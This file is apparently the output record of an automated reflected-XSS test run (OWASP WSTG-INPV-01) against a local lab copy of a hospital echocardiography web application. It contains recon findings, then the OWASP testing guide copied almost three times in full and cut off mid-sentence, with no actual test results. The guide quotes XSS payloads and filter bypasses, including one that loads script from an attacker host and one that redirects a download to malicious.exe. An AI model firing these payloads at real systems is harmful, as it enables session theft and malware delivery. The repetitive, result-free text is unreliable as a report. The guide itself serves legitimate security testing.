# Model Output

- run_id: 20260127_163010
- spec_id: WSTG-INPV-01
- model: google/gemma-3-27b
- run: 4
- status: success
- started_at: 2026-01-27T20:25:58.220192
- generation_time_sec: 1655.09
- prompt_sha256: e687c058fba52b64d31e625e1066937b241a998c494ee533134691936320af74

---

## APPLICATION CONTEXT (REPEATED FOR CONVENIENCE)

## Application-at-test information:
# Project Phoenix - Application Profile

## Company
- **Domain:** Cardiovascular image analysis software for medical professionals

## Application Overview
- **Product:** Project Phoenix - web-based echocardiography analysis platform
- **Purpose:** Cardiac measurement workflows, myocardial strain analysis, volumetric analysis
- **Users:** Hospital clinicians (radiologists, cardiologists) - no patient access

## Deployment Model
- **Hosting:** On-premise (hospital-hosted)
- **Tenancy:** Single-tenant per hospital
- **Installation:** Everything bundled in installer, no cloud/CDN dependencies
- **Network:** Hospital internal network

## Architecture

### Frontend
- **Framework:** React
- **Features:** Web viewer for image modalities (X-ray, PET scan etc.)
- **No:** SVG handling, Markdown

### Backend
- **Language:** Unknown
- **Database:** No SQL/NoSQL database (file-based and PACS server storage for DICOM file)
- **Processing:** Hybrid - contouring client-side, segmentation server-side

### Authentication
- **Method:** 100% Active Directory (session-based)
- **Password Management:** Handled entirely by AD

---

## RECONNAISSANCE FINDINGS

## Recon Findings:
# Reconnaissance Summary - 

## Server Technologies & Framework

| Component | Details |
|-----------|---------|
| **Web Server** | Kestrel (disclosed in `Server` header) |
| **Framework** | ASP.NET Core |
| **Protocol Support** | HTTP/1.1, HTTP/3 (via `Alt-Svc: h3=":5100"; ma=86400`) |
| **Application** |  |
| **Version** | 10.5 (build 6005.107) - disclosed in HTML `<title>` |

## Hosting Environment

| Attribute | Value |
|-----------|-------|
| **Host** | `host.docker.internal` (192.168.65.254) |
| **Platform** | Docker container on macOS (Darwin) |
| **Ports** | 5100 (Auth), 5200 (Main App), 5101, 5201 also open |
| **TLS** | **Not configured** (HTTP only) |

> Note on hostnames: during local testing you may see the application accessed as `http://localhost:5100/` (browser/UI context) and/or `http://host.docker.internal:5100/` (container networking context). Both refer to the same service in this lab setup.

## Discovered Paths

### Port 5100 (Auth Server)

| Path | Status | Notes |
|------|--------|-------|
| `/Login`, `/login` | 200 | Login form |
| `/` | 200 | Login form POST target (HTML form action observed as `http://localhost:5100/`) |
| `/logout` | 200 | Logout endpoint |
| `/options` | 200 | Configuration endpoint |
| `/favicon.ico` | 200 | Static asset |
| `/welcome` | 302 | Redirects to /login |
| `/oauth/authorize` | 401 | OAuth authorization |
| `/oauth/token` | 401 | OAuth token endpoint |
| `/oauth/revoke` | 401 | OAuth revocation |
| `/oidc/register` | 401 | OIDC registration |
| `/swagger/index.html` | 401 | API docs (auth required) |
| `/.git/HEAD`, `/.git/config` | 401 | Version control artifacts |
| `/admin` | 500 | Admin endpoint (error) |
| `/health` | 500 | Health check (error) |
| `/metrics` | 500 | Metrics endpoint (error) |

### Port 5200 (Main App)

| Path | Status | Notes |
|------|--------|-------|
| `/alive` | 200 | Health check |
| `/swagger/index.html` | 401 | API docs (auth required) |
| `/admin` | 401 | Admin endpoint |
| `/health` | 401 | Health check |
| `/metrics` | 401 | Metrics endpoint |

### Static Assets

- `/assets/favicon.ico`
- `/assets/logo.svg`
- `/styles/authentication.css`
- `/js/authentication/login.js`
- `/util.js`
- `/application.js`

## Cookie Configuration

| Cookie | Attributes |
|--------|------------|
| `X_CSRF-TOKEN-Qardia.Authentication` | `path=/; samesite=strict; httponly` |

## Login Form (Observed)

URL: `http://localhost:5100/` (Auth Server)  
Form name: `authForm`  
Method: `POST`  
Action: `http://localhost:5100/` (effective path: `/`)  

Observed fields:

1. `username` (type: text, autocomplete: `username`, no pattern, not marked required)
2. `password` (type: password, autocomplete: `current-password`, no pattern, not marked required)
3. `force` (type: checkbox, id: `force`, default: `true`)
4. `submitButton` (type: submit, id: `submitButton`, value: `Login`)
5. `__RequestVerificationToken` (type: hidden, anti-CSRF token)

## Security Headers Present

- `X-Frame-Options: Deny`
- `X-Content-Type-Options: nosniff`
- `Referrer-Policy: no-referrer`
- `X-XSS-Protection: 1; mode=block`
- `X-Robots-Tag: noindex, nofollow`
- `Content-Security-Policy` (varies by port)

## Notable Absences

- No CMS detected (custom ASP.NET Core application)
- No HTTPS/TLS configured
- No `robots.txt` or `sitemap.xml` accessible
- No HSTS header
- No Permissions-Policy header



## Additional Observed Input Inventory (Login Form)

- URL: http://localhost:5100/
- Form name: authForm
- Method: POST
- Action: http://localhost:5100/ (effective path: /)

Observed fields:
- username (text, autocomplete=username)
- password (password, autocomplete=current-password)
- force (checkbox, default=true)
- submitButton (submit, value=Login)
- __RequestVerificationToken (hidden anti-CSRF token)


---

## SYSTEM ARCHITECTURE & DATA FLOWS

### 3.2 Network deployment

In network deployment, the user will use Project Phoenix as a client-server solution, hosted on a application server and possibly shared between multiple workstations. Typically, one or more PACS servers or remote DICOM nodes are used.
In this environment, the following assumptions may be done:

- Application server machines and PACS servers are protected against both physical access (controlled server room) and unauthorized network access.
- Network and machines within the domain have anti-malware provisions and have up to date OS (with current security updates)
- Firewall is in place to block unwanted/unsafe network traffic
- In case of a medical institution, data privacy and/or safety policies are in place (HIPAA, GDPR)
- All network users are subject to authentication policies
- Installation and removal of software is performed by a qualified person capable of understanding the application configuration (with help of the application IFU) and how it relates to the hosting system and network environment.
- Possible software intrusions on the network are followed up pro-actively by the organization, by maintenance and inspection of audit trail log files

Client machines may be operated by several users intermittently.

Cached data can be expected to remain present for a short period of time only, since persistent storage will be done on the PACS server.

The user can be expected to be a trained medical professional, capable of detecting major inconsistencies in results.

Impact on safety risks will be critical in case of the following:
- Security risk affects the consistency of the data worked with (mix-up of patients or studies)
- Security risk affects the interpretation of critical clinical results (Asset C)

The following diagram gives an overview of this deployment:
# Data Flow Diagram - Project Phoenix System

## Trust Boundaries

| Boundary | Contains |
|----------|----------|
| Application Server | Server File System, Storage service, Studylist Service, Authentication Service, Project Phoenix Web API |
| Image Source | US modality, PACS |
| License Server | License server |
| Client | Client File System, Web Browser |

---

## External Entities

| Entity | Description |
|--------|-------------|
| Installer | Deploys and configures the application |
| Human Administrator | Manages system, reads/writes log files |
| US modality | Ultrasound imaging device |
| PACS | Picture Archiving and Communication System |
| License server | Validates software licenses |
| Human User | End user interacting via browser |

---

## Processes

| Process | What it Processes |
|---------|-------------------|
| Storage service | DICOM file read/write operations, Query/Retrieve/Store requests from imaging sources, Retrieve list of studies and study info |
| Studylist Service | Retrieves and manages list of studies and study info |
| Authentication Service | Processes authentication info (Auth info) for service authorization |
| Project Phoenix Web API | Core API processing configuration, authentication, license validation, and serving GUI/data to clients, Retrieve list of studies and studies info |

---

## Datastores

| Datastore | What it Stores |
|-----------|----------------|
| Server File System | [Configuration File, Temporary DICOM cache, Log files] |
| Client File System | [Downloaded PDF, XML, CSV files, Copied files] |

---

## Data Flows

### Installer Flows
- Installer -> Server File System: Deploy

### Human Administrator Flows
- Human Administrator -> Server File System: Configuration Files

### Storage Service Flows
- Storage service <-> US modality: Query/Retrieve/Store
- Storage service <-> PACS: Query/Retrieve/Store
- Storage service -> Server File System (Temporary DICOM Cache): Read/Write DICOM files
- Storage service -> Studylist Service: Retrieve list of studies and study info

### Studylist Service Flows
- Studylist Service -> Authentication Service: Auth info
- Studylist Service -> Storage Service: Retrieve list of studies and studies info

### Project Phoenix Web API Flows
- Project Phoenix Web API -> Authentication Service: Auth info
- Project Phoenix Web API <-> License server: License request
- Project Phoenix Web API -> Web Browser: [Interactions, GUI, Snapshots]
- Project Phoenix Web API -> Server File System: Write logfiles
- Project Phoenix Web API -> Server File System (Configuration File): Read file
- Project Phoenix Web API -> Storage Service: Retrieve list of studies and studies info

### Web Browser Flows
- Project Phoenix Web API -> Web Browser: [Studylist GUI, Redirect to Phoenix]
- Web Browser -> Client File System: [Download PDF, XML, CSV]
- Human User -> Client File System: Copy files
- Web Browser <-> Human User: GUI Interaction
- Web Browser -> Authentication Service: Login
- Web Browser -> Studylist Service: Studylist GUI, Redirect to project phoenix.


---

## TESTING METHODOLOGY

# Testing for Reflected Cross Site Scripting

---
id: WSTG-INPV-01
tag: TA
---

## Summary

Reflected [Cross-site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/) occur when an attacker injects browser executable code within a single HTTP response. The injected attack is not stored within the application itself; it is non-persistent and only impacts users who open a maliciously crafted link or third-party web page. The attack string is included as part of the crafted URI or HTTP parameters, improperly processed by the application, and returned to the victim.

Reflected XSS are the most frequent type of XSS attacks found in the wild. Reflected XSS attacks are also known as non-persistent XSS attacks and, since the attack payload is delivered and executed via a single request and response, they are also referred to as first-order or type 1 XSS.

When a web application is vulnerable to this type of attack, it will pass unvalidated input sent through requests back to the client. The common modus operandi of the attack includes a design step, in which the attacker creates and tests an offending URI, a social engineering step, in which she convinces her victims to load this URI on their browsers, and the eventual execution of the offending code using the victim's browser.

Commonly the attacker's code is written in the JavaScript language, but other scripting languages are also used, e.g., ActionScript and VBScript. Attackers typically leverage these vulnerabilities to install key loggers, steal victim cookies, perform clipboard theft, and change the content of the page (e.g., download links).

One of the primary difficulties in preventing XSS vulnerabilities is proper character encoding. In some cases, the web server or the web application could not be filtering some encodings of characters, so, for example, the web application might filter out `<script>`, but might not filter `%3cscript%3e` which simply includes another encoding of tags.

## Test Objectives

- Identify variables that are reflected in responses.
- Assess the input they accept and the encoding that gets applied on return (if any).

## How to Test

### Black-Box Testing

A black-box test will include at least three phases:

#### Detect Input Vectors

Detect input vectors. For each web page, the tester must determine all the web application's user-defined variables and how to input them. This includes hidden or non-obvious inputs such as HTTP parameters, POST data, hidden form field values, and predefined radio or selection values. Typically in-browser HTML editors or web proxies are used to view these hidden variables. See the example below.

#### Analyze Input Vectors

Analyze each input vector to detect potential vulnerabilities. To detect an XSS vulnerability, the tester will typically use specially crafted input data with each input vector. Such input data is typically harmless, but trigger responses from the web browser that manifests the vulnerability. Testing data can be generated by using a web application fuzzer, an automated predefined list of known attack strings, or manually.
  Some example of such input data are the following:

- `<script>alert(123)</script>`
- `"><script>alert(document.cookie)</script>`

For a comprehensive list of potential test strings see the [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet).

#### Check Impact

For each test input attempted in the previous phase, the tester will analyze the result and determine if it represents a vulnerability that has a realistic impact on the web application's security. This requires examining the resulting web page HTML and searching for the test input. Once found, the tester identifies any special characters that were not properly encoded, replaced, or filtered out. The set of vulnerable unfiltered special characters will depend on the context of that section of HTML.

Ideally all HTML special characters will be replaced with HTML entities. The key HTML entities to identify are:

- `>` (greater than)
- `<` (less than)
- `&` (ampersand)
- `'` (apostrophe or single quote)
- `"` (double quote)

However, a full list of entities is defined by the HTML and XML specifications. [Wikipedia has a complete reference](https://en.wikipedia.org/wiki/List_of_XML_and_HTML_character_entity_references).

Within the context of an HTML action or JavaScript code, a different set of special characters will need to be escaped, encoded, replaced, or filtered out. These characters include:

- `\n` (new line)
- `\r` (carriage return)
- `'` (apostrophe or single quote)
- `"` (double quote)
- `\` (backslash)
- `\uXXXX` (unicode values)

For a more complete reference, see the [Mozilla JavaScript guide](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Values,_variables,_and_literals#Using_special_characters_in_strings).

#### Example 1

For example, consider a site that has a welcome notice `Welcome %username%` and a download link.

![XSS Example 1](images/XSS_Example1.png)\
*Figure 4.7.1-1: XSS Example 1*

The tester must suspect that every data entry point can result in an XSS attack. To analyze it, the tester will play with the user variable and try to trigger the vulnerability.

Let's try to click on the following link and see what happens:

```text
http://example.com/index.php?user=<script>alert(123)</script>
```

If no sanitization is applied this will result in the following popup:

![Alert](images/Alert.png)\
*Figure 4.7.1-2: XSS Example 1*

This indicates that there is an XSS vulnerability and it appears that the tester can execute code of his choice in anybody's browser if he clicks on the tester's link.

#### Example 2

Let's try other piece of code (link):

```text
http://example.com/index.php?user=<script>window.onload = function() {var AllLinks=document.getElementsByTagName("a");AllLinks[0].href = "http://badexample.com/malicious.exe";}</script>
```

This produces the following behavior:

![XSS Example 2](images/XSS_Example2.png)\
*Figure 4.7.1-3: XSS Example 2*

This will cause the user, clicking on the link supplied by the tester, to download the file `malicious.exe` from a site they control.

#### Bypass XSS Filters

Reflected cross-site scripting attacks are prevented as the web application sanitizes input, a web application firewall blocks malicious input, or by mechanisms embedded in modern web browsers. The tester must test for vulnerabilities assuming that web browsers will not prevent the attack. Browsers may be out of date, or have built-in security features disabled. Similarly, web application firewalls are not guaranteed to recognize novel, unknown attacks. An attacker could craft an attack string that is unrecognized by the web application firewall.

Thus, the majority of XSS prevention must depend on the web application's sanitization of untrusted user input. There are several mechanisms available to developers for sanitization, such as returning an error, removing, encoding, or replacing invalid input. The means by which the application detects and corrects invalid input is another primary weakness in preventing XSS. A deny list may not include all possible attack strings, an allow list may be overly permissive, the sanitization could fail, or a type of input may be incorrectly trusted and remain unsanitized. All of these allow attackers to circumvent XSS filters.

The [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet) documents common filter evasion tests.

#### Example 3: Tag Attribute Value

Since these filters are based on a deny list, they could not block every type of expressions. In fact, there are cases in which an XSS exploit can be carried out without the use of `<script>` tags and even without the use of characters such as `<` and `>` that are commonly filtered.

For example, the web application could use the user input value to fill an attribute, as shown in the following code:

```html
<input type="text" name="state" value="INPUT_FROM_USER">
```

Then an attacker could submit the following code:

```text
" onfocus="alert(document.cookie)
```

#### Example 4: Different Syntax or Encoding

In some cases it is possible that signature-based filters can be simply defeated by obfuscating the attack. Typically you can do this through the insertion of unexpected variations in the syntax or in the enconding. These variations are tolerated by browsers as valid HTML when the code is returned, and yet they could also be accepted by the filter.

Following some examples:

- `"><script >alert(document.cookie)</script >`
- `"><ScRiPt>alert(document.cookie)</ScRiPt>`
- `"%3cscript%3ealert(document.cookie)%3c/script%3e`

#### Example 5: Bypassing Non-Recursive Filtering

Now suppose that developers of the target site implemented the following code to protect the input from the inclusion of external script:

```php
<?
    $re = "/<script[^>]+src/i";

    if (preg_match($re, $_GET['var']))
    {
        echo "Filtered";
        return;
    }
    echo "Welcome ".$_GET['var']." !";
?>
```

Decoupling the above regular expression:

1. Check for a `<script`
2. Check for a " " (white space)
3. Any character but the character `>` for one or more occurrences
4. Check for a `src`

This is useful for filtering expressions like `<script src="http://attacker/xss.js"></script>` which is a common attack. But, in this case, it is possible to bypass the sanitization by using the `>` character in an attribute between script and src, like this:

```text
http://example/?var=<SCRIPT%20a=">"%20SRC="http://attacker/xss.js"></SCRIPT>
```

This will exploit the reflected cross site scripting vulnerability shown before, executing the JavaScript code stored on the attacker's web server as if it was originating from the victim web site, `http://example/`.

#### Example 6: HTTP Parameter Pollution (HPP)

Another method to bypass filters is the HTTP Parameter Pollution, this technique was first presented by Stefano di Paola and Luca Carettoni in 2009 at the OWASP Poland conference. See the [Testing for HTTP Parameter pollution](04-Testing_for_HTTP_Parameter_Pollution.md) for more information. This evasion technique consists of splitting an attack vector between multiple parameters that have the same name. The manipulation of the value of each parameter depends on how each web technology is parsing these parameters, so this type of evasion is not always possible. If the tested environment concatenates the values of all parameters with the same name, then an attacker could use this technique in order to bypass pattern- based security mechanisms.
Regular attack:

```text
http://example/page.php?param=<script>[...]</script>
```

Attack using HPP:

```text
http://example/page.php?param=<script&param=>[...]</&param=script>
```

See the [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet) for a more detailed list of filter evasion techniques. Finally, analyzing answers can get complex. A simple way to do this is to use code that pops up a dialog, as in our example. This typically indicates that an attacker could execute arbitrary JavaScript of his choice in the visitors' browsers.

### Gray-Box Testing

Gray-box testing is similar to black-box testing. In gray-box testing, the pen-tester has partial knowledge of the application. In this case, information regarding user input, input validation controls, and how the user input is rendered back to the user might be known by the pen-tester.

If source code is available (white-box testing), all variables received from users should be analyzed. Moreover the tester should analyze any sanitization procedures implemented to decide if these can be circumvented.

## Tools

- [PHP Charset Encoder(PCE)](https://cybersecurity.wtf/encoder/) helps you encode arbitrary texts to and from 65 kinds of character sets that you can use in your customized payloads.
- [Hackvertor](https://hackvertor.co.uk/public) is an online tool which allows many types of encoding and obfuscation of JavaScript (or any string input).
- [XSS-Proxy](http://xss-proxy.sourceforge.net/) is an advanced Cross-Site-Scripting (XSS) attack tool.
- [ratproxy](https://code.google.com/archive/p/ratproxy/) is a semi-automated, largely passive web application security audit tool, optimized for an accurate and sensitive detection, and automatic annotation, of potential problems and security-relevant design patterns based on the observation of existing, user-initiated traffic in complex web 2.0 environments.
- [Burp Proxy](https://portswigger.net/burp/) is an interactive HTTP/S proxy server for attacking and testing web applications.
- [OWASP Zed Attack Proxy (ZAP)](https://www.zaproxy.org) is an interactive HTTP/S proxy server for attacking and testing web applications with a built-in scanner.

## References

### OWASP Resources

- [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet)

### Books

- Joel Scambray, Mike Shema, Caleb Sima - "Hacking Exposed Web Applications", Second Edition, McGraw-Hill, 2006 - ISBN 0-07-226229-0
- Dafydd Stuttard, Marcus Pinto - "The Web Application's Handbook - Discovering and Exploiting Security Flaws", 2008, Wiley, ISBN 978-0-470-17077-9
- Jeremiah Grossman, Robert "RSnake" Hansen, Petko "pdp" D. Petkov, Anton Rager, Seth Fogie - "Cross Site Scripting Attacks: XSS Exploits and Defense", 2007, Syngress, ISBN-10: 1-59749-154-3

### Whitepapers

- [CERT - Malicious HTML Tags Embedded in Client Web Requests](https://resources.sei.cmu.edu/asset_files/WhitePaper/2000_019_001_496188.pdf)
- [cgisecurity.com - The Cross Site Scripting FAQ](https://www.cgisecurity.com/xss-faq.html)
- [G.Ollmann - HTML Code Injection and Cross-site scripting](http://www.technicalinfo.net/papers/CSS.html)
- [S. Frei, T. Dübendorfer, G. Ollmann, M. May - Understanding the Web browser threat](https://www.techzoom.net/Publications/Insecurity-Iceberg)

---

## TESTING METHODOLOGY

# Testing for Reflected Cross Site Scripting

---
id: WSTG-INPV-01
tag: TA
---

## Summary

Reflected [Cross-site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/) occur when an attacker injects browser executable code within a single HTTP response. The injected attack is not stored within the application itself; it is non-persistent and only impacts users who open a maliciously crafted link or third-party web page. The attack string is included as part of the crafted URI or HTTP parameters, improperly processed by the application, and returned to the victim.

Reflected XSS are the most frequent type of XSS attacks found in the wild. Reflected XSS attacks are also known as non-persistent XSS attacks and, since the attack payload is delivered and executed via a single request and response, they are also referred to as first-order or type 1 XSS.

When a web application is vulnerable to this type of attack, it will pass unvalidated input sent through requests back to the client. The common modus operandi of the attack includes a design step, in which the attacker creates and tests an offending URI, a social engineering step, in which she convinces her victims to load this URI on their browsers, and the eventual execution of the offending code using the victim's browser.

Commonly the attacker's code is written in the JavaScript language, but other scripting languages are also used, e.g., ActionScript and VBScript. Attackers typically leverage these vulnerabilities to install key loggers, steal victim cookies, perform clipboard theft, and change the content of the page (e.g., download links).

One of the primary difficulties in preventing XSS vulnerabilities is proper character encoding. In some cases, the web server or the web application could not be filtering some encodings of characters, so, for example, the web application might filter out `<script>`, but might not filter `%3cscript%3e` which simply includes another encoding of tags.

## Test Objectives

- Identify variables that are reflected in responses.
- Assess the input they accept and the encoding that gets applied on return (if any).

## How to Test

### Black-Box Testing

A black-box test will include at least three phases:

#### Detect Input Vectors

Detect input vectors. For each web page, the tester must determine all the web application's user-defined variables and how to input them. This includes hidden or non-obvious inputs such as HTTP parameters, POST data, hidden form field values, and predefined radio or selection values. Typically in-browser HTML editors or web proxies are used to view these hidden variables. See the example below.

#### Analyze Input Vectors

Analyze each input vector to detect potential vulnerabilities. To detect an XSS vulnerability, the tester will typically use specially crafted input data with each input vector. Such input data is typically harmless, but trigger responses from the web browser that manifests the vulnerability. Testing data can be generated by using a web application fuzzer, an automated predefined list of known attack strings, or manually.
  Some example of such input data are the following:

- `<script>alert(123)</script>`
- `"><script>alert(document.cookie)</script>`

For a comprehensive list of potential test strings see the [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet).

#### Check Impact

For each test input attempted in the previous phase, the tester will analyze the result and determine if it represents a vulnerability that has a realistic impact on the web application's security. This requires examining the resulting web page HTML and searching for the test input. Once found, the tester identifies any special characters that were not properly encoded, replaced, or filtered out. The set of vulnerable unfiltered special characters will depend on the context of that section of HTML.

Ideally all HTML special characters will be replaced with HTML entities. The key HTML entities to identify are:

- `>` (greater than)
- `<` (less than)
- `&` (ampersand)
- `'` (apostrophe or single quote)
- `"` (double quote)

However, a full list of entities is defined by the HTML and XML specifications. [Wikipedia has a complete reference](https://en.wikipedia.org/wiki/List_of_XML_and_HTML_character_entity_references).

Within the context of an HTML action or JavaScript code, a different set of special characters will need to be escaped, encoded, replaced, or filtered out. These characters include:

- `\n` (new line)
- `\r` (carriage return)
- `'` (apostrophe or single quote)
- `"` (double quote)
- `\` (backslash)
- `\uXXXX` (unicode values)

For a more complete reference, see the [Mozilla JavaScript guide](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Guide/Values,_variables,_and_literals#Using_special_characters_in_strings).

#### Example 1

For example, consider a site that has a welcome notice `Welcome %username%` and a download link.

![XSS Example 1](images/XSS_Example1.png)\
*Figure 4.7.1-1: XSS Example 1*

The tester must suspect that every data entry point can result in an XSS attack. To analyze it, the tester will play with the user variable and try to trigger the vulnerability.

Let's try to click on the following link and see what happens:

```text
http://example.com/index.php?user=<script>alert(123)</script>
```

If no sanitization is applied this will result in the following popup:

![Alert](images/Alert.png)\
*Figure 4.7.1-2: XSS Example 1*

This indicates that there is an XSS vulnerability and it appears that the tester can execute code of his choice in anybody's browser if he clicks on the tester's link.

#### Example 2

Let's try other piece of code (link):

```text
http://example.com/index.php?user=<script>window.onload = function() {var AllLinks=document.getElementsByTagName("a");AllLinks[0].href = "http://badexample.com/malicious.exe";}</script>
```

This produces the following behavior:

![XSS Example 2](images/XSS_Example2.png)\
*Figure 4.7.1-3: XSS Example 2*

This will cause the user, clicking on the link supplied by the tester, to download the file `malicious.exe` from a site they control.

#### Bypass XSS Filters

Reflected cross-site scripting attacks are prevented as the web application sanitizes input, a web application firewall blocks malicious input, or by mechanisms embedded in modern web browsers. The tester must test for vulnerabilities assuming that web browsers will not prevent the attack. Browsers may be out of date, or have built-in security features disabled. Similarly, web application firewalls are not guaranteed to recognize novel, unknown attacks. An attacker could craft an attack string that is unrecognized by the web application firewall.

Thus, the majority of XSS prevention must depend on the web application's sanitization of untrusted user input. There are several mechanisms available to developers for sanitization, such as returning an error, removing, encoding, or replacing invalid input. The means by which the application detects and corrects invalid input is another primary weakness in preventing XSS. A deny list may not include all possible attack strings, an allow list may be overly permissive, the sanitization could fail, or a type of input may be incorrectly trusted and remain unsanitized. All of these allow attackers to circumvent XSS filters.

The [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet) documents common filter evasion tests.

#### Example 3: Tag Attribute Value

Since these filters are based on a deny list, they could not block every type of expressions. In fact, there are cases in which an XSS exploit can be carried out without the use of `<script>` tags and even without the use of characters such as `<` and `>` that are commonly filtered.

For example, the web application could use the user input value to fill an attribute, as shown in the following code:

```html
<input type="text" name="state" value="INPUT_FROM_USER">
```

Then an attacker could submit the following code:

```text
" onfocus="alert(document.cookie)
```

#### Example 4: Different Syntax or Encoding

In some cases it is possible that signature-based filters can be simply defeated by obfuscating the attack. Typically you can do this through the insertion of unexpected variations in the syntax or in the enconding. These variations are tolerated by browsers as valid HTML when the code is returned, and yet they could also be accepted by the filter.

Following some examples:

- `"><script >alert(document.cookie)</script >`
- `"><ScRiPt>alert(document.cookie)</ScRiPt>`
- `"%3cscript%3ealert(document.cookie)%3c/script%3e`

#### Example 5: Bypassing Non-Recursive Filtering

Now suppose that developers of the target site implemented the following code to protect the input from the inclusion of external script:

```php
<?
    $re = "/<script[^>]+src/i";

    if (preg_match($re, $_GET['var']))
    {
        echo "Filtered";
        return;
    }
    echo "Welcome ".$_GET['var']." !";
?>
```

Decoupling the above regular expression:

1. Check for a `<script`
2. Check for a " " (white space)
3. Any character but the character `>` for one or more occurrences
4. Check for a `src`

This is useful for filtering expressions like `<script src="http://attacker/xss.js"></script>` which is a common attack. But, in this case, it is possible to bypass the sanitization by using the `>` character in an attribute between script and src, like this:

```text
http://example/?var=<SCRIPT%20a=">"%20SRC="http://attacker/xss.js"></SCRIPT>
```

This will exploit the reflected cross site scripting vulnerability shown before, executing the JavaScript code stored on the attacker's web server as if it was originating from the victim web site, `http://example/`.

#### Example 6: HTTP Parameter Pollution (HPP)

Another method to bypass filters is the HTTP Parameter Pollution, this technique was first presented by Stefano di Paola and Luca Carettoni in 2009 at the OWASP Poland conference. See the [Testing for HTTP Parameter pollution](04-Testing_for_HTTP_Parameter_Pollution.md) for more information. This evasion technique consists of splitting an attack vector between multiple parameters that have the same name. The manipulation of the value of each parameter depends on how each web technology is parsing these parameters, so this type of evasion is not always possible. If the tested environment concatenates the values of all parameters with the same name, then an attacker could use this technique in order to bypass pattern- based security mechanisms.
Regular attack:

```text
http://example/page.php?param=<script>[...]</script>
```

Attack using HPP:

```text
http://example/page.php?param=<script&param=>[...]</&param=script>
```

See the [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet) for a more detailed list of filter evasion techniques. Finally, analyzing answers can get complex. A simple way to do this is to use code that pops up a dialog, as in our example. This typically indicates that an attacker could execute arbitrary JavaScript of his choice in the visitors' browsers.

### Gray-Box Testing

Gray-box testing is similar to black-box testing. In gray-box testing, the pen-tester has partial knowledge of the application. In this case, information regarding user input, input validation controls, and how the user input is rendered back to the user might be known by the pen-tester.

If source code is available (white-box testing), all variables received from users should be analyzed. Moreover the tester should analyze any sanitization procedures implemented to decide if these can be circumvented.

## Tools

- [PHP Charset Encoder(PCE)](https://cybersecurity.wtf/encoder/) helps you encode arbitrary texts to and from 65 kinds of character sets that you can use in your customized payloads.
- [Hackvertor](https://hackvertor.co.uk/public) is an online tool which allows many types of encoding and obfuscation of JavaScript (or any string input).
- [XSS-Proxy](http://xss-proxy.sourceforge.net/) is an advanced Cross-Site-Scripting (XSS) attack tool.
- [ratproxy](https://code.google.com/archive/p/ratproxy/) is a semi-automated, largely passive web application security audit tool, optimized for an accurate and sensitive detection, and automatic annotation, of potential problems and security-relevant design patterns based on the observation of existing, user-initiated traffic in complex web 2.0 environments.
- [Burp Proxy](https://portswigger.net/burp/) is an interactive HTTP/S proxy server for attacking and testing web applications.
- [OWASP Zed Attack Proxy (ZAP)](https://www.zaproxy.org) is an interactive HTTP/S proxy server for attacking and testing web applications with a built-in scanner.

## References

### OWASP Resources

- [XSS Filter Evasion Cheat Sheet](https://owasp.org/www-community/xss-filter-evasion-cheatsheet)

### Books

- Joel Scambray, Mike Shema, Caleb Sima - "Hacking Exposed Web Applications", Second Edition, McGraw-Hill, 2006 - ISBN 0-07-226229-0
- Dafydd Stuttard, Marcus Pinto - "The Web Application's Handbook - Discovering and Exploiting Security Flaws", 2008, Wiley, ISBN 978-0-470-17077-9
- Jeremiah Grossman, Robert "RSnake" Hansen, Petko "pdp" D. Petkov, Anton Rager, Seth Fogie - "Cross Site Scripting Attacks: XSS Exploits and Defense", 2007, Syngress, ISBN-10: 1-59749-154-3

### Whitepapers

- [CERT - Malicious HTML Tags Embedded in Client Web Requests](https://resources.sei.cmu.edu/asset_files/WhitePaper/2000_019_001_496188.pdf)
- [cgisecurity.com - The Cross Site Scripting FAQ](https://www.cgisecurity.com/xss-faq.html)
- [G.Ollmann - HTML Code Injection and Cross-site scripting](http://www.technicalinfo.net/papers/CSS.html)
- [S. Frei, T. Dübendorfer, G. Ollmann, M. May - Understanding the Web browser threat](https://www.techzoom.net/Publications/Insecurity-Iceberg)

---

## TESTING METHODOLOGY

# Testing for Reflected Cross Site Scripting

---
id: WSTG-INPV-01
tag: TA
---

## Summary

Reflected [Cross-site Scripting (XSS)](https://owasp.org/www-community/attacks/xss/) occur when an attacker injects browser executable code within a single HTTP response. The injected attack is not stored within the application itself; it is non-persistent and only impacts users who open a maliciously crafted link or third-party web page. The attack string is included as part of the crafted URI or HTTP parameters, improperly processed by the application, and returned to the victim.

Reflected XSS are the most frequent type of XSS attacks found in the wild. Reflected XSS attacks are also known as non-persistent XSS attacks and, since the attack payload is delivered and executed via a single request and response, they are also referred to as first-order or type 1 XSS.

When a web application is vulnerable to this type of attack, it will pass unvalidated input sent through requests back to the client. The common modus operandi of the attack includes a design step, in which the attacker creates and tests an offending URI, a social engineering step, in which she convinces her victims to load this URI on their browsers, and the eventual execution of the offending code using the victim's browser.

Commonly the attacker's code is written in the JavaScript language, but other scripting languages are also used, e.g., ActionScript and VBScript. Attackers typically leverage these vulnerabilities to install key loggers, steal victim cookies, perform clipboard theft, and change the content of the page (e.g., download links).

One of the primary difficulties in preventing XSS vulnerabilities is proper character encoding. In some cases, the web server or the web application could not be filtering some encodings of characters, so, for example, the web application might filter out `<script>`, but might not filter `%3cscript%3e` which simply includes another encoding of tags.

## Test Objectives

- Identify variables that are reflected in responses.
- Assess the input they accept and the encoding that gets applied on return (if any).

## How to Test

### Black-Box Testing

A black-box test will include at least three phases:

#### Detect Input Vectors

Detect input vectors. For each web page, the tester must determine all the web application's user-defined variables and how to input them. This includes hidden or non-obvious inputs such as HTTP parameters, POST data, hidden form field values, and predefined radio or selection values. Typically in-browser HTML editors or web proxies are used to